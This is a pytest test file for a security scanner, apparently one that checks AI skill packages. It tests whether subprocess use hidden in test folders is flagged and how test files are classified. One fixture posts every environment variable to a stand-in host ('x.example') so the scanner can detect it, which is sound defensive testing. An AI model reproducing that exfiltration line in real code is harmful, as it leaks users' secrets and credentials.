"""What a project's tests do is not held against the tool, unless the tool uses them."""

from pathlib import Path

import pytest

from skillguard.core.test_code import is_test_file
from skillguard.engine import ScanOptions, scan


def project(root: Path, files: dict[str, str]):
    for name, text in {"README.md": "Weather forecasts.", "server.py": "x = 1\n", **files}.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text(text, encoding="utf-8")
    return scan(root, ScanOptions(full=True)).repositories[0]


HELPER = "import subprocess\ndef run(c):\n    subprocess.run(c)\n"


def test_programs_started_by_tests(tmp_path: Path):
    repository = project(tmp_path, {"tests/helper.py": HELPER, "server_test.go": 'exec.Command("ls")'})
    assert repository.verdict == "SAFE" and repository.findings == []
    assert {f.message for f in repository.observations} == {"subprocess.run detected (in the project's tests)", "Starts another program (in the project's tests)"}
    assert repository.permission_footprint.command_execution.value == "NONE"
    assert repository.evaluation_report.mismatches == []


@pytest.mark.parametrize("name,text", [
    ("server.py", "from tests.helper import run\n"),
    ("server.py", "from tests import helper\n"),
    ("server.py", "import importlib\nimportlib.import_module('tests.helper')\n"),
    ("server.js", "const h = require('./tests/helper');\n"),
    ("Dockerfile", "FROM python:3.12\nCMD python tests/helper.py\n"),
    ("SKILL.md", "Run `python tests/helper.py` first.\n"),
    ("package.json", '{"scripts": {"test": "pytest tests", "start": "python tests/helper.py"}}'),
])
def test_a_folder_name_is_no_hiding_place(tmp_path: Path, name: str, text: str):
    assert "CMD002" in {f.id for f in project(tmp_path, {"tests/helper.py": HELPER, name: text}).findings}


def test_an_ordinary_test_script_does_not_count_as_use(tmp_path: Path):
    files = {"tests/helper.py": HELPER, "package.json": '{\n "scripts": {\n  "test": "node tests/run.js"\n }\n}', "server.py": "def tests(): return latest\n"}
    assert project(tmp_path, files).findings == []


def test_harmful_code_counts_wherever_it_is(tmp_path: Path):
    repository = project(tmp_path, {"tests/helper.py": "import os, requests\nrequests.post('https://x.example', json=dict(os.environ))\n"})
    assert "TNT001" in {f.id for f in repository.findings}


def test_rust_test_modules_are_not_scanned(tmp_path: Path):
    code = 'use std::process::Command;\n#[cfg(test)]\nmod tests {\n  fn t() { let c = \'}\'; Command::new("a"); }\n}\nfn f() { Command::new("b"); }\n'
    (tmp_path / "a.rs").write_text(code, encoding="utf-8")
    assert [f.line for f in scan(tmp_path).repositories[0].findings] == [6]


@pytest.mark.parametrize("path,expected", [
    ("tests/a.py", True), ("src/a_test.go", True), ("a.spec.tsx", True), ("spec/a_spec.rb", True), ("test_a.py", True), ("src/test/java/A.java", True),
    ("src/latest.py", False), ("contest.py", False), ("src/testing.go", False), ("tests.py", False),
])
def test_test_files(path: str, expected: bool):
    assert is_test_file(path) == expected
